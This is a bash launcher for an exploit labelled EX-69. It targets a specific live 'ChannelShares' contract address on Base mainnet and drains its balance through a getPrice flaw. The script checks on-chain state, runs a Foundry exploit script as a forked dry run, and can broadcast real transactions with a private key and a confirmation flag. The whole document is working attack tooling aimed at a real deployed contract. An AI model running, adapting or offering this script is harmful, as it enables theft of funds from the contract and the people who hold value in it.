#!/usr/bin/env bash
# EX-69 Chainchat old ChannelShares path-dependent getPrice drain (Base chainId 8453).
# Default: read-only fork dry-run (NO broadcast, NO key required).
# Broadcast is guarded by CONFIRM_BROADCAST=YES_BROADCAST_EX-69 + PRIVATE_KEY + --broadcast.
set -euo pipefail
cd "$(dirname "$0")"

EXPECTED_CHAIN_ID=8453
OLD=0x7b4bc828F63E7CA723c1365aF824d002049E5e74
PIN_BLOCK="${PIN_BLOCK:-73560201}"
MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; elif [[ "${1:-}" == "--dry-run" || -z "${1:-}" ]]; then MODE="dry-run"; else echo "usage: $0 [--dry-run|--broadcast]"; exit 2; fi

if [[ -z "${RPC_URL:-}" ]]; then
  if [[ "$MODE" == "dry-run" ]]; then RPC_URL="https://base-rpc.publicnode.com"; else echo "ABORT: set RPC_URL to a Base RPC." >&2; exit 1; fi
fi
abort(){ echo "ABORT: $*" >&2; exit 1; }

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "$EXPECTED_CHAIN_ID" ]] || abort "wrong chain id $CHAIN_ID (expected $EXPECTED_CHAIN_ID)"

BAL="$(cast balance "$OLD" --rpc-url "$RPC_URL")"
SUPPLY="$(cast call "$OLD" 'channelTotalSupply(uint256)(uint256)' 1 --rpc-url "$RPC_URL" | awk '{print $1}')"
P12="$(cast call "$OLD" 'getPrice(uint256,uint256)(uint256)' 1 2 --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "chain=$CHAIN_ID old=$OLD balance_wei=$BAL supply1=$SUPPLY getPrice(1,2)=$P12"
[[ "$BAL" == "6142083333333333" ]] || abort "old balance != 6142083333333333 wei (state changed; re-derive report)"
[[ "$SUPPLY" == "1" ]] || abort "channel 1 totalSupply != 1"
[[ "$P12" == "1250000000000000" ]] || abort "getPrice(1,2) != 1250000000000000"

if [[ "$MODE" == "dry-run" ]]; then
  echo "=== EX-69 DRY RUN (simulation only; no tx broadcast) pin=$PIN_BLOCK ==="
  DRY_RUN=true forge script script/Exploit.s.sol:ExploitScript --fork-url "$RPC_URL" --fork-block-number "$PIN_BLOCK" -vvv
  echo "=== EX-69 DRY RUN COMPLETE: no transaction signed or broadcast ==="
else
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX-69" ]] || abort "set CONFIRM_BROADCAST=YES_BROADCAST_EX-69 to authorize broadcast"
  [[ -n "${PRIVATE_KEY:-}" ]] || abort "PRIVATE_KEY env required for broadcast (never put it in a file)"
  echo "=== EX-69 BROADCAST chain=$CHAIN_ID old=$OLD ==="
  DRY_RUN=false forge script script/Exploit.s.sol:ExploitScript --rpc-url "$RPC_URL" --broadcast -vvv
fi
